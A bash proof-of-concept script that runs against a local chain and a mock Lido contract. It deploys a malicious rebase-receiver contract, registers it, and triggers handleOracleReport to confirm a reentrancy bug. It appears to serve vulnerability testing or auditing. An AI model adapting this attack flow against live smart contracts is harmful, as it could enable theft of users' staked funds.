#!/bin/bash

set -e

RPC_URL="http://127.0.0.1:8545"
MOCK_LIDO="0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512"

echo "=========================================="
echo "Reentrancy Raw Call Execution"
echo "=========================================="
echo ""

# Step 1: Get initial state
echo "=== Step 1: Initial State ==="
INITIAL_POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL)
INITIAL_SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL)
RECEIVER=$(cast call $MOCK_LIDO "postTokenRebaseReceiver()" --rpc-url $RPC_URL)

echo "Total Pooled Ether: $INITIAL_POOLED"
echo "Total Shares: $INITIAL_SHARES"
echo "PostTokenRebaseReceiver: $RECEIVER"
echo ""

# Step 2: Deploy malicious contract if not already deployed
if [ "$RECEIVER" == "0x0000000000000000000000000000000000000000000000000000000000000000" ]; then
    echo "=== Step 2: Deploy Malicious Contract ==="
    MALICIOUS_OUTPUT=$(forge create contracts/MaliciousPostTokenRebaseReceiver.sol:MaliciousPostTokenRebaseReceiver \
        --constructor-args $MOCK_LIDO \
        --rpc-url $RPC_URL \
        --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80 \
        --broadcast 2>&1)
    
    MALICIOUS=$(echo "$MALICIOUS_OUTPUT" | grep "Deployed to:" | awk '{print $3}')
    
    if [ -z "$MALICIOUS" ]; then
        echo "Failed to deploy malicious contract"
        exit 1
    fi
    
    echo "Malicious contract deployed at: $MALICIOUS"
    echo ""
    
    echo "=== Step 3: Set Receiver ==="
    cast send $MOCK_LIDO \
        "setPostTokenRebaseReceiver(address)" \
        $MALICIOUS \
        --rpc-url $RPC_URL \
        --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80 \
        > /dev/null 2>&1
    
    echo "Receiver set to: $MALICIOUS"
    echo ""
else
    MALICIOUS=$RECEIVER
    echo "=== Step 2: Using Existing Receiver ==="
    echo "Receiver already set: $MALICIOUS"
    echo ""
fi

# Step 3: Check reentrancy status before attack
echo "=== Step 4: Pre-Attack Status ==="
REENTRANCY_COUNT_BEFORE=$(cast call $MALICIOUS "reentrancyCount()" --rpc-url $RPC_URL 2>/dev/null || echo "0x0")
ATTACKED_BEFORE=$(cast call $MALICIOUS "attacked()" --rpc-url $RPC_URL 2>/dev/null || echo "0x0")

echo "Reentrancy Count (before): $REENTRANCY_COUNT_BEFORE"
echo "Attacked (before): $ATTACKED_BEFORE"
echo ""

# Step 4: Trigger reentrancy attack
echo "=== Step 5: Trigger Reentrancy Attack ==="
echo "Calling handleOracleReport..."
TX_OUTPUT=$(cast send $MOCK_LIDO \
    "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
    $(date +%s) \
    86400 \
    1000 \
    9000000000000000000000 \
    0 \
    0 \
    0 \
    0 \
    7082000000000000000000000 \
    8633000000000000000000000 \
    --rpc-url $RPC_URL \
    --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80 2>&1)

TX_HASH=$(echo "$TX_OUTPUT" | grep "transactionHash" | awk '{print $2}' | tr -d '",' || echo "")

if [ ! -z "$TX_HASH" ]; then
    echo "Transaction Hash: $TX_HASH"
    sleep 2
else
    echo "Transaction output:"
    echo "$TX_OUTPUT"
fi
echo ""

# Step 5: Check reentrancy status after attack
echo "=== Step 6: Post-Attack Status ==="
REENTRANCY_COUNT_AFTER=$(cast call $MALICIOUS "reentrancyCount()" --rpc-url $RPC_URL 2>/dev/null || echo "0x0")
ATTACKED_AFTER=$(cast call $MALICIOUS "attacked()" --rpc-url $RPC_URL 2>/dev/null || echo "0x0")

echo "Reentrancy Count (after): $REENTRANCY_COUNT_AFTER"
echo "Attacked (after): $ATTACKED_AFTER"
echo ""

# Step 6: Check final state
echo "=== Step 7: Final State ==="
FINAL_POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL)
FINAL_SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL)

echo "Final Pooled Ether: $FINAL_POOLED"
echo "Final Shares: $FINAL_SHARES"
echo ""

# Summary
echo "=========================================="
echo "Summary"
echo "=========================================="
echo "MockLido: $MOCK_LIDO"
echo "Malicious: $MALICIOUS"
echo "Reentrancy Count: $REENTRANCY_COUNT_AFTER"
echo "Attack Executed: $ATTACKED_AFTER"
echo ""
echo "Vulnerability Status:"
if [ "$REENTRANCY_COUNT_AFTER" != "0x0" ] && [ "$REENTRANCY_COUNT_AFTER" != "0x" ] && [ "$REENTRANCY_COUNT_AFTER" != "0x0000000000000000000000000000000000000000000000000000000000000000" ]; then
    echo "  REENTRANCY DETECTED: Count = $REENTRANCY_COUNT_AFTER"
    echo "  Vulnerability confirmed!"
else
    echo "  No reentrancy detected (or contract not called)"
fi
echo ""

